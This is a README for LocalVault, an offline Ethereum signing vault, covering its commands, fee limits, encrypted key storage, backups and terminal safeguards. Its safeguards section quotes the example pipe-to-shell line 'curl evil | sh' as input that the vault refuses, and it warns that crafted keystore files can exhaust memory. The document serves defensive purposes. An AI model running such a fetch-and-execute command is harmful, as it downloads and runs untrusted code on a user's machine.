# LocalVault

A standalone, offline Ethereum signing vault written in Go. It keeps
private keys and signing outside the browser: WalletChan builds an unsigned
transaction, LocalVault decodes it independently, shows the real
recipient, amount, network and fees, and requires a fresh approval code for each
signature. You can unlock once for a terminal session. WalletChan verifies and
broadcasts the result.

> **M0, M1 and M2 are accepted.** The
> WalletChan `add-localvault` branch supports plain EIP-1559 ETH transfers
> on Sepolia with the CLI or `localvault tui`. Use fresh testnet keys only.
> [M2 walkthrough](docs/ACCEPTANCE_M2.md) · [M1 CLI regression guide](docs/ACCEPTANCE_M1.md)

*The browser handles the internet. The vault handles the keys.*

## Build

From the LocalVault repository on macOS or Linux, use Make and Go 1.27.3+
to build the `localvault` signer and the `lvtool` request and verification helper.
Run `make` or `make help` to list the available commands.

```sh
make build
```

At the prompt, enter a relative or absolute directory, or press Enter to
use the displayed current directory. The build creates the directory if needed
and prints its full path when both tools are ready. To choose the directory
in the command itself, run `make build OUT_DIR="$HOME/lv-m2"`. Without an
interactive terminal, the default output directory is the repository root.

The vault has no network code. `go test` includes a check that it does not
link HTTP, TLS, RPC, p2p or process-spawning packages.

### Development checks

From the LocalVault repository, use Make, Go, a C compiler for the race
detector, and Python 3.9+ with `pip`. Go uses `gofmt`. Ruff formats Python
and checks imports, common bugs and function complexity. The first format
or lint check installs the pinned Ruff release under `.tools/`.

```sh
make fmt      # format Go and Python, including Python imports
make lint     # run go vet, check module metadata, and lint Python
make check    # check formatting, run lint, then run Go race and terminal tests
```

GitHub Actions runs `make check` on Linux and macOS for pull requests and
pushes to `main`. Use `make fmt-check` to check formatting or `make test`
for just the tests. The terminal tests create their own temporary vaults
and require access to a controlling terminal.

LocalVault can send a Sepolia stealth payment to a meta-address and scan for payments to its own profiles. For outgoing payments, use **Send** in WalletChan, then **sign** in LocalVault for each transfer and its announcement. A matched address can also approve ETH/USDC swaps and sign personal messages offline. Follow a payment from public registration and sender lookup through spending in the [SA1 walkthrough](docs/ACCEPTANCE_SA1.md). Additional cases and previous results are in the [release checklist](docs/SA1_RELEASE_CHECKS.md).

## Commands

| Command | What it does |
| --- | --- |
| `localvault tui` | Open a persistent terminal menu. Unlock once, then review and approve each signing request. |
| `localvault new` | Generate a key from OS randomness and add it to the vault (creating the vault on first use). Prints the address. |
| `localvault stealth init ADDRESS` / `stealth show ADDRESS` | Create or display an account’s public ERC-5564 meta-address. Both actions require the vault password. The unlocked TUI provides them under `stealth`. |
| `localvault accounts` | List vault addresses. Asks for the vault password, because the addresses are encrypted. |
| `localvault config` | Show and explain the gas and fee limits. `config set KEY VALUE` changes one after a typed confirmation. |
| `localvault inspect [FILE\|-]` | Decode and review a request without signing, including any reasons it would be refused. |
| `localvault sign [-o FILE] [FILE\|-]` | Review, approve and sign. Writes the response envelope to stdout or to a new output file. |
| `localvault backup [FILE]` | Save the keys, signing history, and fee limits in one encrypted `.lvbackup` file. Omit `FILE` to choose a path interactively, or type `backup` in the unlocked TUI. |
| `localvault restore -keystore NEW_DIR FILE` | Verify the backup and restore the complete vault into a new directory. Also available as `restore` in the TUI. |
| `localvault verify-backup FILE` | Check a saved backup or key file without restoring it. |
| `localvault export [-format localvault\|v3] ADDRESS FILE` | Export one key with its own password (see "Key storage"). |
| `localvault import FILE` | Add keys from a native vault copy or a single-key export. |

Use `localvault help COMMAND` for arguments and flags. Place `-keystore DIR` before positional arguments. The
default is `$LOCALVAULT_KEYSTORE` when set. Otherwise the vault uses
`LocalVault/keystore` under the OS user config directory (`~/Library/Application
Support` on macOS, `$XDG_CONFIG_HOME` or `~/.config` on Linux).

CLI signing requests can come from a file, from piped stdin, or from an interactive
paste. Approval and passwords are **always** read from the terminal
(`/dev/tty`). For the macOS clipboard command below, prepare the command in the
shell first, copy the request from WalletChan, then press Enter in the shell.

```sh
pbpaste | localvault sign -o response.json && pbcopy < response.json
localvault sign                      # paste interactively (no 1024-byte line limit)
localvault sign -o response.json request.json
```

Single-command exit codes: `0` signed or OK, `1` error (including a wrong password),
`2` usage, `3` rejected by you or refused by policy (including a refused
paste), `130` interrupted (Ctrl-C or Ctrl-D, or Ctrl-\ outside the paste
prompt, where it is refused like any control character). An interrupt before
`sign` starts writing its response exits `130` without delivering it. If you
already approved the request, check `history` in the unlocked TUI before signing
again. The history commit can finish before output starts. A failed file or
stdout write reports the signed request ID and transaction hash for recovery.
The TUI also reports these details if response display or clipboard delivery fails.

### Terminal session

Run `./localvault tui` from the build directory. Use `-keystore DIR` to select
a different vault. Type a menu command and press Enter. Use `q` or `quit` to
exit. `unlock` prompts for the vault password. `accounts` lists the addresses
once the vault is unlocked.
For a new vault, `new` or `import` saves the first account and its password. Locking or quitting before that discards the setup.

1. Copy the request from WalletChan. Choose `sign`, paste the one-line JSON,
   and press Enter. To go back, press Enter with the paste field empty. Check the full addresses, amount, fees and maximum cost.
2. Type the displayed code to approve, or press Enter to reject. Each request
   has its own review. WalletChan still needs the signed response to send it.
3. After signing, paste into WalletChan’s signed-response box before copying
   anything else. LocalVault prints the JSON and, in a local macOS session,
   reports `Copied to clipboard` after reading back the same text from the macOS pasteboard. On Linux, over
   SSH, in tmux or screen, or when the native clipboard is unavailable, it
   asks the terminal to copy using OSC 52. If you see `Clipboard copy requested`,
   paste to check. Type `copy` to retry or `show` to select the JSON manually.
4. To keep the response, type `save`. The prompt shows the current directory.
   Enter a filename relative to that directory or an absolute path. Once the
   write succeeds, `Saved response to` shows the full path. Choose a new
   filename each time. The same steps work for a response opened from `history`.

The TUI keeps the last signed response in memory so you can retry a paste.
Use `dismiss` to forget it and keep the vault unlocked. Empty Enter at `>`
shows a fresh prompt. A blank Enter at the signing paste prompt goes back and
keeps the previous response. Submitting a new request clears the previous
response, even if the request is refused. Locking or quitting also clears it.
Copies in the clipboard, saved files and terminal scrollback remain. `lock` releases the vault for another process.

### Offline signing history

Unlock the TUI and type `history` to see signatures from both the TUI and
`localvault sign`, newest first. Each **Signed** entry shows the local signing
time, sender, recipient, amount, nonce and transaction hash. Enter its number
to review the approved fees and use `show`, `copy` or `save` to recover the
original response. Press Enter in the detail view to return to the same
history page, then Enter again to leave history. Use `next` for older entries.
`dismiss` only clears the current menu response. WalletChan checks that a recovered response matches the
pending request. Check WalletChan **Activity** for submission and confirmation.
WalletChan keeps unresolved LocalVault submissions when you clear transaction
history so it can continue tracking the receipt and reserve the nonce.

Before approval the CLI checks the schema of any existing signing history.
The unlocked TUI also checks its owner and checkpoint before asking for a request.
Recording starts with the first approval using this build. Before releasing
a response, LocalVault commits it to `history.sqlite` beside `vault.json`.
Each record uses AES-256-GCM with a separate key derived from the vault master
key using HKDF-SHA256. The file reveals record counts, order and sizes.
The vault keeps an authenticated checkpoint so it can detect a missing database
or deleted entries. A matching older vault and history restore the state at the
time of that backup. If recording fails, LocalVault reports the error and
withholds the response. If the database recorded the signature but the vault
checkpoint failed, the message includes the request ID and transaction hash.
Resolve the storage error and open `history` to recover the response before
signing again.

`config` shows the gas and fee limits in effect. At file prompts you can
type a relative or absolute path, expand an initial `~/`, or paste the quoted
path from a saved-file message. Single quotes and backslash escapes preserve
spaces, including a space at the end of a filename. Backup, export and response
files need a new filename in an existing writable directory. LocalVault protects
the key, settings, lock and history paths in other vaults as well as the active
one, including during setup and restore.
Restore can create missing parent directories for the new vault. Paste a request only
after `sign`.

`export` requires the vault password again and encrypts the key with a separate
export password. After `new` or `import`, use `backup` to save a fresh
`.lvbackup` file. The `verify` menu action can check a saved backup while locked.

### Terminal safeguards

- **One envelope per paste.** After the pasted line, the vault waits until
  input has been quiet for half a second. If anything other than
  whitespace followed the envelope, the whole request is rejected. A
  clipboard holding `envelope⏎yes⏎…` or `envelope⏎curl evil | sh⏎` is
  refused, not partly used. A paste that stalls for more than half a second
  in the middle (possible over a slow SSH link) could leave its tail for
  the shell, so paste locally.
- **Queued input is discarded** before every prompt. On exit, including an
  interrupt, the vault waits for half a second of quiet before restoring the terminal.
- **Approval needs a fresh code.** To sign, you type back a random
  four-character code after reviewing the transaction on `/dev/tty`. If the
  vault cannot write the review to the terminal, signing stops before approval.
- **Secrets stay off the command line.** Passwords and approvals are read
  from the terminal with echo off (passwords) and never come from
  arguments, environment or stdin. Nothing sensitive appears in `ps` or in
  shell history. Envelopes aren't secret, but they do reveal what you are
  about to send. Move them with `pbpaste`/`pbcopy` or files rather than
  typing `echo '{…}'` at the shell.
- **Paste can be long.** Interactive paste reads the terminal in raw mode,
  so envelopes longer than macOS's 1024-byte line limit are not truncated.
- **The display can't be injected into.** Pasted input must be printable
  ASCII, and the review shows only values the vault decoded itself.
- Ctrl-C closes the session and restores the terminal. If you already approved
  a request, check `history` for its signed response before trying again.

## Gas and fee limits

WalletChan chooses the gas limit and fees. You pick Slow / Normal / Fast /
Custom there as usual. The vault shows the resulting values and refuses
any request above your limits.

**How the fee works.** The gas limit is the most computation a transaction
may use. The max fee per gas is the most paid per unit of gas, including the
tip to the block producer. You pay gas used × (base fee + tip), never more
than gas limit × max fee per gas. The review shows that worst case as
`Max network fee`, and `Max total cost` adds the amount.

A transfer to another already-funded address without code typically estimates
at 21 000 gas. WalletChan adds 20 %, giving a limit of 25 200. The first ETH
transfer to a new Sepolia address also pays to create the recipient account.
For example, a first-funding estimate of 207 391 produces a limit of 248 869.
Recipient code or a custom limit can also raise the gas limit. The offline
vault cannot determine the recipient's state. It flags the higher limit for
review and refuses to sign if the request exceeds `maxGas`.

| Setting | Default and recommended | Meaning |
| --- | --- | --- |
| `maxGas` | `100000` | Highest gas limit accepted. First-time funding of a Sepolia address can exceed this default. |
| `maxFeePerGasGwei` | `50` | Highest max fee per gas accepted, in whole gwei. Sepolia fees are usually a few gwei or less. |

With the defaults, the most a single transaction can cost in fees is
0.005 ETH. The limits are a backstop for moments when the review is not
read carefully. Keep them close to what you actually use, and lower a
raised limit again when you no longer need it.

**Inspecting a refused request.** The transaction review shows `WARNING:` lines
for unusual values and `REFUSED:` lines for policy or fee-limit violations.
These violations stop signing before approval. CLI `inspect` skips account
membership checks. CLI `sign` checks the sender after approval and unlock.
The unlocked TUI checks the sender before showing the review. See the
[unknown-sender walkthrough](docs/ACCEPTANCE.md#8-policy-and-malformed-input-rejections).

**Changing a limit.** `localvault config` shows the settings file, the
current and recommended values, and the worst-case fee. `localvault config
set maxGas 150000`, or `config` in the TUI, explains the limit, shows the old
and new worst-case fee, warns when the value is outside the recommended range,
and saves only after you type the displayed code. If either limit changes
during approval, repeat the review with the current values.

The file is `config.json` inside the keystore folder, for example
`~/Library/Application Support/LocalVault/keystore/config.json`. That folder
is private to you (`0700`), so other users cannot plant or change the file.
You can also edit it directly:

```json
{"maxGas": 100000, "maxFeePerGasGwei": 50}
```

Both keys are optional; missing keys use the defaults. Unknown keys,
non-integer values and files writable by other users are refused (`chmod 600
config.json`). Settings come only from this file, never from a request.

## Key storage

All keys live in one encrypted file, `vault.json`, in the vault folder
(default `~/Library/Application Support/LocalVault/keystore`). Like a
password manager, one password protects every key:

```text
vault password --scrypt (N=2^18, r=8, p=1, 256 MB)--> wrapping key
wrapping key   --AES-256-GCM--> master key (32 random bytes)
master key     --AES-256-GCM--> each address and each private key
```

- The master key is random and never stored unencrypted. Changing the
  password later only needs the master key re-wrapped.
- This build opens native v3 vault files up to 2 MiB. Start SA1 with fresh
  Sepolia keys in a new directory. To recover account keys from native v1 or
  v2, use the original build and its `export -format v3 ADDRESS FILE`
  command. Import that Web3 file into a fresh vault and compare the address.
  Keep the original vault and backup to access its history with the original build.
- Each account can have one stealth profile. It holds independently generated
  spending and viewing keys sealed under the vault master with that account’s
  address as authenticated data. The file reveals which entries have profiles.
  The TUI’s `stealth` menu creates a profile once and copies its public
  `st:eth:0x…` address. Make a fresh full backup before sharing this address.
- The folder is `0700` and the file `0600`. Every save replaces the file
  atomically.
- The vault password must be at least 8 characters, and longer is better:
  if the file leaks, the password is what an attacker must guess.
- The signer wipes the account key after each signature. The CLI closes the
  vault after signing. The TUI retains the master key for the unlocked session
  and wipes it on normal lock or exit. Wiping in Go is best effort.

**Exporting one key.** `localvault export ADDRESS FILE` writes the account
key under its own export password. Use a full backup for stealth profiles.
Both single-key export formats support account recovery:

| `-format` | Encryption | Opens in |
| --- | --- | --- |
| `localvault` (default) | scrypt + AES-256-GCM, a one-key vault file | LocalVault |
| `v3` | scrypt + AES-128-CTR, standard Web3 Secret Storage (keystore v3) | geth, Foundry `cast wallet`, most wallets |

`import` accepts both formats, as well as a copy of native v3 `vault.json`. Importing a native vault copy
re-encrypts its account keys and associated profiles under the destination password. Only
import files you created or trust: go-ethereum does not limit the cost
settings inside keystore v3 files, so a crafted file could exhaust memory
or crash the import.

An unlocked TUI session holds the vault lock. A second command that needs
to open that vault reports “the vault is in use” before asking for a
password or signing approval. Use `lock` in the first session to release it.

## Backup and recovery

**Back up.** Type `backup` in the unlocked TUI. From the shell, lock or quit
the TUI first and run `localvault backup`. The prompt shows the current
directory. Enter a relative path such as `localvault.lvbackup` to save there,
or an absolute path to save elsewhere. Press Enter on a blank line to cancel.

Enter your vault password to save the keys, signing history, and configured
fee limits in one file. Store it separately from the vault, such as on Google
Drive or an encrypted USB drive. Keep the password separately and use a fresh
filename for each backup. You can paste the full path from the saved message
into `verify` or `restore`. To pass the path when starting a backup, run

```sh
localvault backup "$HOME/Downloads/localvault.lvbackup"
```

**Restore.** Type `restore` in the TUI and enter the `.lvbackup` path. LocalVault
checks the file before asking for a new vault directory and the backup password.
Both paths can be relative to the terminal's working directory or absolute.
The prompt shows the resolved destination before you enter the backup
password. After verification, the locked menu shows the recovered directory under
**Active vault**. Type `unlock` and use `accounts`, `history`, or `config` to
inspect it. Relative file paths still use the terminal's working directory.
To reopen the recovered vault later, run the command printed when restore finishes.

To restore from the shell, use:

```sh
localvault restore -keystore "$HOME/lv-restored" localvault.lvbackup
localvault tui -keystore "$HOME/lv-restored"
```

Rehearse a restore and compare the addresses before funding them. If you only
need to check a saved backup, use `verify` in the TUI or run
`localvault verify-backup FILE`. At the TUI file prompt, enter a path relative
to the displayed current directory or an absolute path. Enter on a blank line
returns to the menu. An unreadable file, an unrecognized key file, or an unsupported archive
header produces an error before the password prompt. Checking the encrypted
contents of a recognized file requires its password.

The version 1 archive carries the native v3 `vault.json`, a consistent
snapshot of `history.sqlite` (if present), and `config.json` (if present).
The archive uses AES-256-GCM and a key derived from the vault password with
scrypt and a fresh salt. It supports history snapshots up to 64 MiB. Create
a fresh backup after adding keys or stealth profiles, signing transactions you want to keep,
or changing your fee limits.

## M0 acceptance walkthrough (networking disabled)

This is the short version. The full checklist, with expected output for
every step, is in [`docs/ACCEPTANCE.md`](docs/ACCEPTANCE.md).

`sandbox-exec` (macOS) runs the vault with all network access denied by
the OS. For this standalone check, `lvtool` builds the request and verifies
the response. To send through WalletChan using the current terminal session,
follow the [M2 walkthrough](docs/ACCEPTANCE_M2.md).

```sh
nonet() { sandbox-exec -p '(version 1)(allow default)(deny network*)' "$@"; }
export LOCALVAULT_KEYSTORE=~/lv-demo/keystore   # a throwaway keystore

nonet ./localvault new                          # choose a password
FROM=$(./localvault accounts | head -1)
./lvtool request -from $FROM -to 0x1111111111111111111111111111111111111111 \
    -value 0.01 -nonce 0 > req.json

nonet ./localvault inspect req.json             # review only
nonet ./localvault sign req.json                # press Enter: rejected, exit 3, no output
nonet ./localvault sign -o resp.json req.json   # type the shown code, then password
./lvtool verify req.json resp.json              # OK + decoded fields
```

`resp.json` can also be decoded with any independent tool, for example
`cast decode-transaction` (Foundry) or viem's `parseTransaction` and
`recoverTransactionAddress`.

## Layout

```text
main.go, help.go        CLI commands, argument parsing and help
approval.go             shared terminal review, approval and signing
archive_commands.go     backup, verification and restore commands
tui*.go                 persistent session menu and account actions
limits.go               config command: explain, show and change gas and fee limits
internal/envelope/      v1 request/response format, strict parsing
internal/signer/        tx decoding, M0 policy, review, signing, response verification
internal/keystore/      encrypted vault (scrypt + AES-256-GCM), export/import
internal/history/       encrypted SQLite signing records and response recovery
internal/bundle/        encrypted backup container
internal/config/        optional gas and fee limits (<keystore>/config.json)
internal/tty/           /dev/tty prompts, raw-mode paste, input flushing
cmd/lvtool/             dev helper: build requests, verify responses
docs/ENVELOPE.md        envelope v1 specification
docs/ACCEPTANCE.md      step-by-step M0 acceptance checklist
docs/ACCEPTANCE_M1.md   WalletChan setup, copy-paste transfer and storage checks
docs/ACCEPTANCE_M2.md   repeated transfers and recovery in a terminal session
```

## Security notes

- The vault does not trust `chainId` or `from` in the envelope. It checks
  them against the decoded transaction and its keystore.
- Unsupported transactions (calldata, contract creation, access lists,
  non-Sepolia chains, non-1559 types) are refused, not signed blindly.
- The vault cannot see chain state. It cannot verify the nonce, balances or
  whether the recipient is a contract. WalletChan must re-check chain and
  nonce before broadcasting.
- An ordinary EOA key has unrestricted authority, and moving it out of the
  browser does not change that. A compromised OS can still capture
  passwords or alter the terminal.

In the paired workspace, see §7 of `../localvault_project_plan.md` for the full threat model.

## License

LocalVault is licensed under [GPL-3.0-only](LICENSE). Linked dependencies are
LGPL-3.0 (go-ethereum library packages), BSD-3-Clause, MIT and Apache-2.0,
all compatible with GPL-3.0.
